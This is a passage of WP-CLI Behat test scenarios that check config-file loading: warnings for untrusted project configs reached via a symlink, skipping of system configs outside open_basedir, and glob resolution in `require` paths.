    # The symlink resolves `require` against evil/, so safe/'s approval must not carry over.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version` from 'evil'
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      EVIL_BOOTSTRAP
      """
    And the return code should be 0

  @skip-windows @skip-macos
  Scenario: System config outside open_basedir is skipped without a warning
    Given an empty directory

    # When testing a Phar, open_basedir has to allow the Phar itself to be loaded.
    When I run `wp --skip-wordpress eval "echo Phar::running( false ) ? dirname( Phar::running( false ) ) : getcwd();"`
    Then save STDOUT as {WP_CLI_DIR}

    When I try `{INVOKE_WP_CLI_WITH_PHP_ARGS--d open_basedir={FRAMEWORK_ROOT}/..:{RUN_DIR}:{WP_CLI_DIR}} --version --debug`
    Then STDOUT should contain:
      """
      WP-CLI
      """
    And STDERR should contain:
      """
      System config path outside open_basedir, skipping: /etc/wp-cli/config.yml
      """
    And STDOUT should not contain:
      """
      File(/etc/wp-cli/config.yml)
      """
    And STDERR should not contain:
      """
      File(/etc/wp-cli/config.yml)
      """

    When I try `{INVOKE_WP_CLI_WITH_PHP_ARGS--d open_basedir=/} --version --debug`
    Then STDERR should not contain:
      """
      System config path outside open_basedir
      """

  @skip-windows
  Scenario: Globs in `require` are relative to the config file when open_basedir is set
    Given an empty directory
    And a cmds/foo.php file:
      """
      <?php echo basename( __FILE__ ) . ' ' . basename( getcwd() ) . "\n";
      """
    And a sub/empty.txt file:
      """
      """
    And a wp-cli.yml file:
      """
      require: cmds/*.php
      """

    When I try `{INVOKE_WP_CLI_WITH_PHP_ARGS--d open_basedir=/} --version` from 'sub'
    Then STDOUT should contain:
      """
      foo.php sub
      """
